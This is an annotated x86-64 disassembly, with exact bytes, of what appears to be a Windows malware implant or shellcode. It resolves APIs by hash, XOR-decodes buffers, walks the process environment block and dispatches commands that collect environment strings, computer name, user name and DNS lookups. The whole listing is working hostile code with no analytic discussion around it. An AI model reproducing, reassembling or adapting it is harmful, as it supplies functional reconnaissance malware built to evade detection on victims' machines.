000027b1: 7e 33                      jle 0x27e6
000027b3: 45 8d 45 ff                lea r8d, [r13 - 1]
000027b7: 48 89 fa                   mov rdx, rdi
000027ba: 31 c0                      xor eax, eax
000027bc: 45 31 c9                   xor r9d, r9d
000027bf: 49 01 f8                   add r8, rdi
000027c2: eb 10                      jmp 0x27d4
000027c4: 0f 1f 40 00                nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
000027c8: 48 63 c8                   movsxd rcx, eax
000027cb: 48 83 c2 01                add rdx, 1
000027cf: 0f b6 74 0c 60             movzx esi, byte ptr [rsp + rcx + 0x60]
000027d4: 83 c0 01                   add eax, 1
000027d7: 40 30 32                   xor byte ptr [rdx], sil
000027da: 83 f8 04                   cmp eax, 4
000027dd: 41 0f 44 c1                cmove eax, r9d
000027e1: 4c 39 c2                   cmp rdx, r8
000027e4: 75 e2                      jne 0x27c8
000027e6: 48 8b 8c 24 f0 04 00 00    mov rcx, qword ptr [rsp + 0x4f0]
000027ee: 44 89 6c 24 20             mov dword ptr [rsp + 0x20], r13d
000027f3: 49 89 f9                   mov r9, rdi
000027f6: 44 8b 84 24 f8 04 00 00    mov r8d, dword ptr [rsp + 0x4f8]
000027fe: 48 89 ca                   mov rdx, rcx
00002801: e8 fa d9 ff ff             call 0x200
00002806: 48 8b 84 24 f8 04 00 00    mov rax, qword ptr [rsp + 0x4f8]
0000280e: 48 83 bc 24 c0 04 00 00 00 cmp qword ptr [rsp + 0x4c0], 0
00002817: 48 8b 94 24 f0 04 00 00    mov rdx, qword ptr [rsp + 0x4f0]
0000281f: 0f 84 b7 02 00 00          je 0x2adc
00002825: 48 8d 44 02 f8             lea rax, [rdx + rax - 8]
0000282a: 48 89 da                   mov rdx, rbx
0000282d: 4c 89 e1                   mov rcx, r12
00002830: 48 89 84 24 00 05 00 00    mov qword ptr [rsp + 0x500], rax
00002838: e8 b3 db ff ff             call 0x3f0
0000283d: 4c 8b 43 24                mov r8, qword ptr [rbx + 0x24]
00002841: 31 d2                      xor edx, edx
00002843: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
0000284c: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002850: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002854: ff 94 24 c8 02 00 00       call qword ptr [rsp + 0x2c8]
0000285b: 4c 8b 43 10                mov r8, qword ptr [rbx + 0x10]
0000285f: 31 d2                      xor edx, edx
00002861: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
0000286a: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
0000286e: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002872: ff 94 24 c8 02 00 00       call qword ptr [rsp + 0x2c8]
00002879: 4c 8b 43 3c                mov r8, qword ptr [rbx + 0x3c]
0000287d: 31 d2                      xor edx, edx
0000287f: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002888: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
0000288c: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002890: ff 94 24 c8 02 00 00       call qword ptr [rsp + 0x2c8]
00002897: 4c 8b 43 30                mov r8, qword ptr [rbx + 0x30]
0000289b: 31 d2                      xor edx, edx
0000289d: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
000028a6: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
000028aa: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
000028ae: ff 94 24 c8 02 00 00       call qword ptr [rsp + 0x2c8]
000028b5: 49 89 d8                   mov r8, rbx
000028b8: 31 d2                      xor edx, edx
000028ba: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
000028c3: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
000028c7: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
000028cb: ff 94 24 c8 02 00 00       call qword ptr [rsp + 0x2c8]
000028d2: 4c 8b 84 24 10 05 00 00    mov r8, qword ptr [rsp + 0x510]
000028da: 31 d2                      xor edx, edx
000028dc: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
000028e5: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
000028e9: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
000028ed: ff 94 24 c8 02 00 00       call qword ptr [rsp + 0x2c8]
000028f4: 4c 8b 84 24 c0 04 00 00    mov r8, qword ptr [rsp + 0x4c0]
000028fc: 4d 85 c0                   test r8, r8
000028ff: 0f 84 ad 01 00 00          je 0x2ab2
00002905: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
0000290e: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002912: 31 d2                      xor edx, edx
00002914: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002918: ff 94 24 c8 02 00 00       call qword ptr [rsp + 0x2c8]
0000291f: 48 c7 c1 ff ff ff ff       mov rcx, 0xffffffffffffffff
00002926: ba ff ff ff ff             mov edx, 0xffffffff
; --- wait logic: WaitForSingleObject((HANDLE)-1, INFINITE) [rcx=-1, edx=-1] (blocking wait variant) ---
0000292b: ff 94 24 a8 02 00 00       call qword ptr [rsp + 0x2a8]
00002932: 31 c9                      xor ecx, ecx
00002934: ff 94 24 c0 02 00 00       call qword ptr [rsp + 0x2c0]
0000293b: 48 8d 65 d0                lea rsp, [rbp - 0x30]
0000293f: 5b                         pop rbx
00002940: 5e                         pop rsi
00002941: 5f                         pop rdi
00002942: 41 5c                      pop r12
00002944: 41 5d                      pop r13
00002946: 41 5e                      pop r14
00002948: 5d                         pop rbp
00002949: c3                         ret
0000294a: 8d 50 ff                   lea edx, [rax - 1]
0000294d: 83 fa 01                   cmp edx, 1
00002950: 0f 86 01 02 00 00          jbe 0x2b57
00002956: 83 f8 03                   cmp eax, 3
00002959: 0f 84 59 02 00 00          je 0x2bb8
0000295f: 48 8b 53 10                mov rdx, qword ptr [rbx + 0x10]
00002963: 48 85 d2                   test rdx, rdx
00002966: 0f 84 b1 fd ff ff          je 0x271d
0000296c: 8b 4b 0c                   mov ecx, dword ptr [rbx + 0xc]
0000296f: 85 c9                      test ecx, ecx
00002971: 74 22                      je 0x2995
00002973: 31 c0                      xor eax, eax
00002975: eb 0d                      jmp 0x2984
00002977: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00002980: 48 8b 53 10                mov rdx, qword ptr [rbx + 0x10]
00002984: 30 0c 02                   xor byte ptr [rdx + rax], cl
00002987: 8b 4b 0c                   mov ecx, dword ptr [rbx + 0xc]
0000298a: 48 83 c0 01                add rax, 1
0000298e: 39 c1                      cmp ecx, eax
00002990: 77 ee                      ja 0x2980
00002992: 8b 43 08                   mov eax, dword ptr [rbx + 8]
00002995: 83 f8 04                   cmp eax, 4
00002998: 0f 84 28 03 00 00          je 0x2cc6
0000299e: 8d 50 fb                   lea edx, [rax - 5]
000029a1: 83 fa 01                   cmp edx, 1
000029a4: 0f 86 8b 02 00 00          jbe 0x2c35
000029aa: 83 f8 07                   cmp eax, 7
000029ad: 0f 85 6a fd ff ff          jne 0x271d
000029b3: 4c 8b 84 24 08 02 00 00    mov r8, qword ptr [rsp + 0x208]
000029bb: ba 20 87 b8 1e             mov edx, 0x1eb88720   ; API hash 0x1eb88720 -> GetEnvironmentStringsA
000029c0: 4c 89 e1                   mov rcx, r12
000029c3: e8 f8 e5 ff ff             call 0xfc0
000029c8: 4c 8b 84 24 08 02 00 00    mov r8, qword ptr [rsp + 0x208]
000029d0: ba e6 82 88 21             mov edx, 0x218882e6   ; API hash 0x218882e6 -> FreeEnvironmentStringsA
000029d5: 4c 89 e1                   mov rcx, r12
000029d8: 48 89 84 24 68 02 00 00    mov qword ptr [rsp + 0x268], rax
000029e0: e8 db e5 ff ff             call 0xfc0
000029e5: 48 89 84 24 70 02 00 00    mov qword ptr [rsp + 0x270], rax
000029ed: ff 94 24 68 02 00 00       call qword ptr [rsp + 0x268]
000029f4: 49 89 c5                   mov r13, rax
000029f7: 48 85 c0                   test rax, rax
000029fa: 0f 84 1d fd ff ff          je 0x271d
00002a00: 80 38 00                   cmp byte ptr [rax], 0
00002a03: 48 89 c6                   mov rsi, rax
00002a06: 75 1a                      jne 0x2a22
00002a08: eb 55                      jmp 0x2a5f
00002a0a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00002a10: 48 89 f1                   mov rcx, rsi
00002a13: e8 08 06 00 00             call 0x3020
00002a18: 48 8d 74 06 01             lea rsi, [rsi + rax + 1]
00002a1d: 80 3e 00                   cmp byte ptr [rsi], 0
00002a20: 74 3d                      je 0x2a5f
00002a22: 48 8b 53 10                mov rdx, qword ptr [rbx + 0x10]
00002a26: 48 89 f1                   mov rcx, rsi
00002a29: e8 22 06 00 00             call 0x3050
00002a2e: 48 89 c7                   mov rdi, rax
00002a31: 48 85 c0                   test rax, rax
00002a34: 74 da                      je 0x2a10
00002a36: 48 8b 4b 10                mov rcx, qword ptr [rbx + 0x10]
00002a3a: e8 e1 05 00 00             call 0x3020
00002a3f: 4c 8d 74 07 01             lea r14, [rdi + rax + 1]
00002a44: 4c 89 f1                   mov rcx, r14
00002a47: e8 d4 05 00 00             call 0x3020
00002a4c: 4c 89 f1                   mov rcx, r14
00002a4f: 48 89 c2                   mov rdx, rax
00002a52: e8 f9 f2 ff ff             call 0x1d50
00002a57: 48 89 84 24 c0 04 00 00    mov qword ptr [rsp + 0x4c0], rax
00002a5f: 4c 89 e9                   mov rcx, r13
00002a62: ff 94 24 70 02 00 00       call qword ptr [rsp + 0x270]
00002a69: e9 af fc ff ff             jmp 0x271d
00002a6e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00002a70: 4c 89 e1                   mov rcx, r12
00002a73: e8 48 e3 ff ff             call 0xdc0
00002a78: e9 95 fc ff ff             jmp 0x2712
00002a7d: 48 8b 94 24 f0 04 00 00    mov rdx, qword ptr [rsp + 0x4f0]
00002a85: 48 8b 84 24 f8 04 00 00    mov rax, qword ptr [rsp + 0x4f8]
00002a8d: 41 bd 08 00 00 00          mov r13d, 8
00002a93: 48 8d 4c 02 f8             lea rcx, [rdx + rax - 8]
00002a98: ba 08 00 00 00             mov edx, 8
00002a9d: e8 ae f2 ff ff             call 0x1d50
00002aa2: 48 89 c7                   mov rdi, rax
00002aa5: 48 8b 84 24 c0 04 00 00    mov rax, qword ptr [rsp + 0x4c0]
00002aad: e9 8f fc ff ff             jmp 0x2741
00002ab2: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002abb: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002abf: 49 89 f8                   mov r8, rdi
00002ac2: 31 d2                      xor edx, edx
00002ac4: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002ac8: ff 94 24 c8 02 00 00       call qword ptr [rsp + 0x2c8]
00002acf: 4c 8b 84 24 c0 04 00 00    mov r8, qword ptr [rsp + 0x4c0]
00002ad7: e9 29 fe ff ff             jmp 0x2905
00002adc: 48 8d 44 02 f0             lea rax, [rdx + rax - 0x10]
00002ae1: e9 44 fd ff ff             jmp 0x282a
00002ae6: 48 8b 84 24 f8 04 00 00    mov rax, qword ptr [rsp + 0x4f8]
00002aee: 48 8b 94 24 f0 04 00 00    mov rdx, qword ptr [rsp + 0x4f0]
00002af6: 4c 8d 4c 02 f8             lea r9, [rdx + rax - 8]
00002afb: 45 85 ed                   test r13d, r13d
00002afe: 7e 3d                      jle 0x2b3d
00002b00: 45 8d 45 ff                lea r8d, [r13 - 1]
00002b04: 4c 89 ca                   mov rdx, r9
00002b07: 31 c0                      xor eax, eax
00002b09: 45 31 d2                   xor r10d, r10d
00002b0c: 4d 01 c8                   add r8, r9
00002b0f: eb 13                      jmp 0x2b24
00002b11: 0f 1f 80 00 00 00 00       nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00002b18: 48 63 c8                   movsxd rcx, eax
00002b1b: 48 83 c2 01                add rdx, 1
00002b1f: 0f b6 4c 0c 60             movzx ecx, byte ptr [rsp + rcx + 0x60]
00002b24: 83 c0 01                   add eax, 1
00002b27: 30 0a                      xor byte ptr [rdx], cl
00002b29: 83 f8 04                   cmp eax, 4
00002b2c: 41 0f 44 c2                cmove eax, r10d
00002b30: 49 39 d0                   cmp r8, rdx
00002b33: 75 e3                      jne 0x2b18
00002b35: 44 8b 84 24 08 05 00 00    mov r8d, dword ptr [rsp + 0x508]
00002b3d: 48 8b 8c 24 10 05 00 00    mov rcx, qword ptr [rsp + 0x510]
00002b45: 44 89 6c 24 20             mov dword ptr [rsp + 0x20], r13d
00002b4a: 48 89 ca                   mov rdx, rcx
00002b4d: e8 ae d6 ff ff             call 0x200
00002b52: e9 2d fc ff ff             jmp 0x2784
00002b57: 4c 8b 84 24 08 02 00 00    mov r8, qword ptr [rsp + 0x208]
00002b5f: ba 2b e8 d4 e1             mov edx, 0xe1d4e82b   ; API hash 0xe1d4e82b -> GetComputerNameExA
00002b64: 4c 89 e1                   mov rcx, r12
00002b67: e8 54 e4 ff ff             call 0xfc0
00002b6c: 31 c9                      xor ecx, ecx
00002b6e: ba 04 01 00 00             mov edx, 0x104
00002b73: 48 89 84 24 a0 02 00 00    mov qword ptr [rsp + 0x2a0], rax
00002b7b: e8 d0 f1 ff ff             call 0x1d50
00002b80: c7 44 24 60 04 01 00 00    mov dword ptr [rsp + 0x60], 0x104
00002b88: 31 c9                      xor ecx, ecx
00002b8a: 83 7b 08 01                cmp dword ptr [rbx + 8], 1
00002b8e: 0f 94 c1                   sete cl
00002b91: 48 89 84 24 c0 04 00 00    mov qword ptr [rsp + 0x4c0], rax
00002b99: 48 89 c2                   mov rdx, rax
00002b9c: 4c 8d 44 24 60             lea r8, [rsp + 0x60]
00002ba1: 83 c1 01                   add ecx, 1
00002ba4: ff 94 24 a0 02 00 00       call qword ptr [rsp + 0x2a0]
00002bab: 48 8b 8c 24 c0 04 00 00    mov rcx, qword ptr [rsp + 0x4c0]
00002bb3: e9 6d fb ff ff             jmp 0x2725
00002bb8: 45 31 c0                   xor r8d, r8d
00002bbb: 48 8d 54 24 60             lea rdx, [rsp + 0x60]
00002bc0: 4c 89 e1                   mov rcx, r12
00002bc3: c6 44 24 68 00             mov byte ptr [rsp + 0x68], 0
00002bc8: 48 b8 61 64 76 61 70 69 33 32 movabs rax, 0x3233697061766461   ; literal "advapi32"
00002bd2: 48 89 44 24 60             mov qword ptr [rsp + 0x60], rax
00002bd7: e8 74 e2 ff ff             call 0xe50
00002bdc: 48 89 84 24 18 02 00 00    mov qword ptr [rsp + 0x218], rax
00002be4: 49 89 c0                   mov r8, rax
00002be7: 48 85 c0                   test rax, rax
00002bea: 0f 84 2d fb ff ff          je 0x271d
00002bf0: 4c 89 e1                   mov rcx, r12
00002bf3: ba 07 90 b6 81             mov edx, 0x81b69007   ; API hash 0x81b69007 -> GetUserNameA
00002bf8: e8 c3 e3 ff ff             call 0xfc0
00002bfd: 31 c9                      xor ecx, ecx
00002bff: ba 04 01 00 00             mov edx, 0x104
00002c04: 48 89 84 24 30 02 00 00    mov qword ptr [rsp + 0x230], rax
00002c0c: e8 3f f1 ff ff             call 0x1d50
00002c11: c7 44 24 38 04 01 00 00    mov dword ptr [rsp + 0x38], 0x104
00002c19: 48 8d 54 24 38             lea rdx, [rsp + 0x38]
00002c1e: 48 89 84 24 c0 04 00 00    mov qword ptr [rsp + 0x4c0], rax
00002c26: 48 89 c1                   mov rcx, rax
00002c29: ff 94 24 30 02 00 00       call qword ptr [rsp + 0x230]
00002c30: e9 e8 fa ff ff             jmp 0x271d
00002c35: 45 31 c0                   xor r8d, r8d
00002c38: b8 70 69 00 00             mov eax, 0x6970
00002c3d: 48 8d 54 24 60             lea rdx, [rsp + 0x60]
00002c42: 4c 89 e1                   mov rcx, r12
00002c45: c7 44 24 60 64 6e 73 61    mov dword ptr [rsp + 0x60], 0x61736e64   ; literal "dnsa"
00002c4d: 66 89 44 24 64             mov word ptr [rsp + 0x64], ax
00002c52: c6 44 24 66 00             mov byte ptr [rsp + 0x66], 0
00002c57: e8 f4 e1 ff ff             call 0xe50
00002c5c: ba e2 48 ca f9             mov edx, 0xf9ca48e2   ; API hash 0xf9ca48e2 -> DnsQuery_A
00002c61: 4c 89 e1                   mov rcx, r12
00002c64: 49 89 c0                   mov r8, rax
00002c67: 48 89 84 24 28 02 00 00    mov qword ptr [rsp + 0x228], rax
00002c6f: e8 4c e3 ff ff             call 0xfc0
00002c74: 4c 8b 84 24 28 02 00 00    mov r8, qword ptr [rsp + 0x228]
00002c7c: ba 3a c7 49 1d             mov edx, 0x1d49c73a   ; API hash 0x1d49c73a -> DnsFree
00002c81: 4c 89 e1                   mov rcx, r12
00002c84: 48 89 84 24 58 02 00 00    mov qword ptr [rsp + 0x258], rax
00002c8c: e8 2f e3 ff ff             call 0xfc0
00002c91: 83 7b 08 06                cmp dword ptr [rbx + 8], 6
00002c95: 4c 8b 43 10                mov r8, qword ptr [rbx + 0x10]
00002c99: 4c 89 e1                   mov rcx, r12
00002c9c: 48 89 84 24 60 02 00 00    mov qword ptr [rsp + 0x260], rax
00002ca4: ba 05 00 00 00             mov edx, 5
00002ca9: b8 10 00 00 00             mov eax, 0x10
00002cae: 0f 44 d0                   cmove edx, eax
00002cb1: e8 2a e2 ff ff             call 0xee0
00002cb6: 48 89 84 24 c0 04 00 00    mov qword ptr [rsp + 0x4c0], rax
00002cbe: 48 89 c1                   mov rcx, rax
00002cc1: e9 5f fa ff ff             jmp 0x2725
00002cc6: ba 33 32 00 00             mov edx, 0x3233
00002ccb: 45 31 c0                   xor r8d, r8d
00002cce: 4c 89 e1                   mov rcx, r12
00002cd1: c6 44 24 3e 00             mov byte ptr [rsp + 0x3e], 0
00002cd6: 66 89 54 24 3c             mov word ptr [rsp + 0x3c], dx
00002cdb: 48 8d 54 24 38             lea rdx, [rsp + 0x38]
00002ce0: c7 44 24 38 77 73 32 5f    mov dword ptr [rsp + 0x38], 0x5f327377   ; literal "ws2_"
00002ce8: e8 63 e1 ff ff             call 0xe50
00002ced: ba bf cd 70 54             mov edx, 0x5470cdbf   ; API hash 0x5470cdbf -> WSAStartup
00002cf2: 4c 89 e1                   mov rcx, r12
00002cf5: 49 89 c0                   mov r8, rax
00002cf8: 48 89 84 24 20 02 00 00    mov qword ptr [rsp + 0x220], rax
00002d00: e8 bb e2 ff ff             call 0xfc0
00002d05: 4c 8b 84 24 20 02 00 00    mov r8, qword ptr [rsp + 0x220]
00002d0d: ba 7c 5d 59 2d             mov edx, 0x2d595d7c   ; API hash 0x2d595d7c -> WSACleanup; literal "|]Y-"
00002d12: 4c 89 e1                   mov rcx, r12
00002d15: 48 89 84 24 38 02 00 00    mov qword ptr [rsp + 0x238], rax
00002d1d: e8 9e e2 ff ff             call 0xfc0
00002d22: 4c 8b 84 24 20 02 00 00    mov r8, qword ptr [rsp + 0x220]
00002d2a: ba 42 fb ae 33             mov edx, 0x33aefb42   ; API hash 0x33aefb42 -> gethostbyname
00002d2f: 4c 89 e1                   mov rcx, r12
00002d32: 48 89 84 24 40 02 00 00    mov qword ptr [rsp + 0x240], rax
00002d3a: e8 81 e2 ff ff             call 0xfc0
00002d3f: 4c 8b 84 24 20 02 00 00    mov r8, qword ptr [rsp + 0x220]
00002d47: ba 2c 9a fb c8             mov edx, 0xc8fb9a2c   ; API hash 0xc8fb9a2c -> inet_ntoa
00002d4c: 4c 89 e1                   mov rcx, r12
00002d4f: 48 89 84 24 48 02 00 00    mov qword ptr [rsp + 0x248], rax
00002d57: e8 64 e2 ff ff             call 0xfc0
00002d5c: 48 8d 54 24 60             lea rdx, [rsp + 0x60]
00002d61: b9 02 02 00 00             mov ecx, 0x202
00002d66: 48 89 84 24 50 02 00 00    mov qword ptr [rsp + 0x250], rax
00002d6e: ff 94 24 38 02 00 00       call qword ptr [rsp + 0x238]
00002d75: 85 c0                      test eax, eax
00002d77: 75 43                      jne 0x2dbc
00002d79: 48 8b 4b 10                mov rcx, qword ptr [rbx + 0x10]
00002d7d: ff 94 24 48 02 00 00       call qword ptr [rsp + 0x248]
00002d84: 48 85 c0                   test rax, rax
00002d87: 74 33                      je 0x2dbc
00002d89: 48 8b 40 18                mov rax, qword ptr [rax + 0x18]
00002d8d: 48 8b 00                   mov rax, qword ptr [rax]
00002d90: 48 85 c0                   test rax, rax
00002d93: 74 27                      je 0x2dbc
00002d95: 8b 08                      mov ecx, dword ptr [rax]
00002d97: ff 94 24 50 02 00 00       call qword ptr [rsp + 0x250]
00002d9e: 48 89 c1                   mov rcx, rax
00002da1: 49 89 c5                   mov r13, rax
00002da4: e8 77 02 00 00             call 0x3020
00002da9: 4c 89 e9                   mov rcx, r13
00002dac: 48 89 c2                   mov rdx, rax
00002daf: e8 9c ef ff ff             call 0x1d50
00002db4: 48 89 84 24 c0 04 00 00    mov qword ptr [rsp + 0x4c0], rax
00002dbc: ff 94 24 40 02 00 00       call qword ptr [rsp + 0x240]
00002dc3: 48 8b 8c 24 c0 04 00 00    mov rcx, qword ptr [rsp + 0x4c0]
00002dcb: e9 55 f9 ff ff             jmp 0x2725
00002dd0: 41 55                      push r13
00002dd2: 4d 89 cd                   mov r13, r9
00002dd5: 41 54                      push r12
00002dd7: 55                         push rbp
00002dd8: 4c 89 c5                   mov rbp, r8
00002ddb: 57                         push rdi
00002ddc: 56                         push rsi
00002ddd: 53                         push rbx
00002dde: 48 89 d3                   mov rbx, rdx
00002de1: 48 83 ec 58                sub rsp, 0x58
00002de5: 4c 8b a4 24 b0 00 00 00    mov r12, qword ptr [rsp + 0xb0]
00002ded: 48 8b bc 24 b8 00 00 00    mov rdi, qword ptr [rsp + 0xb8]
00002df5: 41 8b 84 24 08 03 00 00    mov eax, dword ptr [r12 + 0x308]
00002dfd: 85 c0                      test eax, eax
00002dff: 75 1f                      jne 0x2e20
00002e01: 48 83 3b 00                cmp qword ptr [rbx], 0
00002e05: 0f 84 b5 00 00 00          je 0x2ec0
00002e0b: 48 83 c4 58                add rsp, 0x58
00002e0f: 5b                         pop rbx
00002e10: 5e                         pop rsi
00002e11: 5f                         pop rdi
00002e12: 5d                         pop rbp
00002e13: 41 5c                      pop r12
00002e15: 41 5d                      pop r13
00002e17: c3                         ret
00002e18: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00002e20: 49 8b 94 24 10 03 00 00    mov rdx, qword ptr [r12 + 0x310]
00002e28: 48 89 ce                   mov rsi, rcx
00002e2b: 41 b8 01 00 00 00          mov r8d, 1
00002e31: 4c 89 e1                   mov rcx, r12
00002e34: e8 17 e0 ff ff             call 0xe50
00002e39: 48 89 06                   mov qword ptr [rsi], rax
00002e3c: 48 89 c2                   mov rdx, rax
00002e3f: 48 63 40 3c                movsxd rax, dword ptr [rax + 0x3c]
00002e43: 48 01 d0                   add rax, rdx
00002e46: 8b 48 50                   mov ecx, dword ptr [rax + 0x50]
00002e49: 44 8b 50 2c                mov r10d, dword ptr [rax + 0x2c]
00002e4d: 8b 40 1c                   mov eax, dword ptr [rax + 0x1c]
00002e50: 4c 89 57 68                mov qword ptr [rdi + 0x68], r10
00002e54: 48 89 ca                   mov rdx, rcx
00002e57: 48 89 47 60                mov qword ptr [rdi + 0x60], rax
00002e5b: 48 89 4f 58                mov qword ptr [rdi + 0x58], rcx
00002e5f: 48 89 4c 24 48             mov qword ptr [rsp + 0x48], rcx
00002e64: 48 8b 0e                   mov rcx, qword ptr [rsi]
00002e67: e8 e4 ee ff ff             call 0x1d50
00002e6c: 48 89 47 50                mov qword ptr [rdi + 0x50], rax
00002e70: 48 8b 06                   mov rax, qword ptr [rsi]
00002e73: 48 85 c0                   test rax, rax
00002e76: 74 89                      je 0x2e01
00002e78: 48 89 47 48                mov qword ptr [rdi + 0x48], rax
00002e7c: 48 8d 44 24 44             lea rax, [rsp + 0x44]
00002e81: 49 89 f0                   mov r8, rsi
00002e84: 4c 89 e1                   mov rcx, r12
00002e87: 48 89 44 24 28             mov qword ptr [rsp + 0x28], rax
00002e8c: 4c 8d 4c 24 48             lea r9, [rsp + 0x48]
00002e91: 48 c7 c2 ff ff ff ff       mov rdx, 0xffffffffffffffff
00002e98: c7 44 24 20 04 00 00 00    mov dword ptr [rsp + 0x20], 4
00002ea0: c7 44 24 44 00 00 00 00    mov dword ptr [rsp + 0x44], 0
00002ea8: e8 63 0b 00 00             call 0x3a10
00002ead: 85 c0                      test eax, eax
00002eaf: 75 0f                      jne 0x2ec0
00002eb1: 48 8b 06                   mov rax, qword ptr [rsi]
00002eb4: 48 89 03                   mov qword ptr [rbx], rax
00002eb7: 48 85 c0                   test rax, rax
00002eba: 0f 85 4b ff ff ff          jne 0x2e0b
00002ec0: 4d 8b 04 24                mov r8, qword ptr [r12]
00002ec4: ba 11 15 41 df             mov edx, 0xdf411511   ; API hash 0xdf411511 -> NtAllocateVirtualMemory
00002ec9: 4c 89 e1                   mov rcx, r12
00002ecc: e8 ef e0 ff ff             call 0xfc0
00002ed1: 31 d2                      xor edx, edx
00002ed3: 41 b8 01 00 00 00          mov r8d, 1
00002ed9: 49 89 84 24 60 01 00 00    mov qword ptr [r12 + 0x160], rax
00002ee1: 48 89 c1                   mov rcx, rax
00002ee4: e8 87 e9 ff ff             call 0x1870
00002ee9: 49 8b 8c 24 60 01 00 00    mov rcx, qword ptr [r12 + 0x160]
00002ef1: 66 41 89 84 24 68 01 00 00 mov word ptr [r12 + 0x168], ax
00002efa: e8 a1 e5 ff ff             call 0x14a0
00002eff: 45 31 c9                   xor r9d, r9d
00002f02: 49 89 e8                   mov r8, rbp
00002f05: 4c 89 e1                   mov rcx, r12
00002f08: 49 89 84 24 70 01 00 00    mov qword ptr [r12 + 0x170], rax
00002f10: 48 c7 c2 ff ff ff ff       mov rdx, 0xffffffffffffffff
00002f17: c7 44 24 30 04 00 00 00    mov dword ptr [rsp + 0x30], 4
00002f1f: c7 44 24 28 00 30 00 00    mov dword ptr [rsp + 0x28], 0x3000
00002f27: 4c 89 6c 24 20             mov qword ptr [rsp + 0x20], r13
00002f2c: e8 af 06 00 00             call 0x35e0
00002f31: 85 c0                      test eax, eax
00002f33: 0f 85 d2 fe ff ff          jne 0x2e0b
00002f39: 48 8b 45 00                mov rax, qword ptr [rbp]
00002f3d: 48 89 03                   mov qword ptr [rbx], rax
00002f40: 48 83 c4 58                add rsp, 0x58
00002f44: 5b                         pop rbx
00002f45: 5e                         pop rsi
00002f46: 5f                         pop rdi
00002f47: 5d                         pop rbp
00002f48: 41 5c                      pop r12
00002f4a: 41 5d                      pop r13
00002f4c: c3                         ret
00002f4d: 90                         nop
00002f4e: 90                         nop
00002f4f: 90                         nop
00002f50: 45 31 c0                   xor r8d, r8d
00002f53: 48 85 c9                   test rcx, rcx
00002f56: 74 3c                      je 0x2f94
00002f58: 0f b6 11                   movzx edx, byte ptr [rcx]
00002f5b: 4c 8d 49 01                lea r9, [rcx + 1]
00002f5f: 84 d2                      test dl, dl
00002f61: 74 31                      je 0x2f94
00002f63: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00002f68: 89 d1                      mov ecx, edx
00002f6a: 89 d0                      mov eax, edx
00002f6c: c0 fa 03                   sar dl, 3
00002f6f: 49 83 c1 01                add r9, 1
00002f73: c0 f8 06                   sar al, 6
00002f76: 83 e1 0f                   and ecx, 0xf
00002f79: 83 e2 08                   and edx, 8
00002f7c: 49 c1 e0 04                shl r8, 4
00002f80: 01 c8                      add eax, ecx
00002f82: 09 c2                      or edx, eax
00002f84: 48 0f be c2                movsx rax, dl
00002f88: 41 0f b6 51 ff             movzx edx, byte ptr [r9 - 1]
00002f8d: 49 09 c0                   or r8, rax
00002f90: 84 d2                      test dl, dl
00002f92: 75 d4                      jne 0x2f68
00002f94: 4c 89 c0                   mov rax, r8
00002f97: c3                         ret
00002f98: 90                         nop
00002f99: 90                         nop
00002f9a: 90                         nop
00002f9b: 90                         nop
00002f9c: 90                         nop
00002f9d: 90                         nop
00002f9e: 90                         nop
00002f9f: 90                         nop
00002fa0: 48 85 c9                   test rcx, rcx
00002fa3: 74 2b                      je 0x2fd0
00002fa5: 48 85 d2                   test rdx, rdx
00002fa8: 74 26                      je 0x2fd0
00002faa: 45 31 c9                   xor r9d, r9d
00002fad: 4d 85 c0                   test r8, r8
00002fb0: 74 18                      je 0x2fca
00002fb2: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00002fb8: 42 0f b6 04 0a             movzx eax, byte ptr [rdx + r9]
00002fbd: 42 88 04 09                mov byte ptr [rcx + r9], al
00002fc1: 49 83 c1 01                add r9, 1
00002fc5: 4d 39 c8                   cmp r8, r9
00002fc8: 75 ee                      jne 0x2fb8
00002fca: 48 89 c8                   mov rax, rcx
00002fcd: c3                         ret
00002fce: 66 90                      nop   ; GAS-encoding override (exact bytes)
00002fd0: 31 c0                      xor eax, eax
00002fd2: c3                         ret
00002fd3: 90                         nop
00002fd4: 90                         nop
00002fd5: 90                         nop
00002fd6: 90                         nop
00002fd7: 90                         nop
00002fd8: 90                         nop
00002fd9: 90                         nop
00002fda: 90                         nop
00002fdb: 90                         nop
00002fdc: 90                         nop
00002fdd: 90                         nop
00002fde: 90                         nop
00002fdf: 90                         nop
00002fe0: 48 85 c9                   test rcx, rcx
00002fe3: 74 2b                      je 0x3010
00002fe5: 48 85 d2                   test rdx, rdx
00002fe8: 74 26                      je 0x3010
00002fea: 31 c0                      xor eax, eax
00002fec: eb 0b                      jmp 0x2ff9
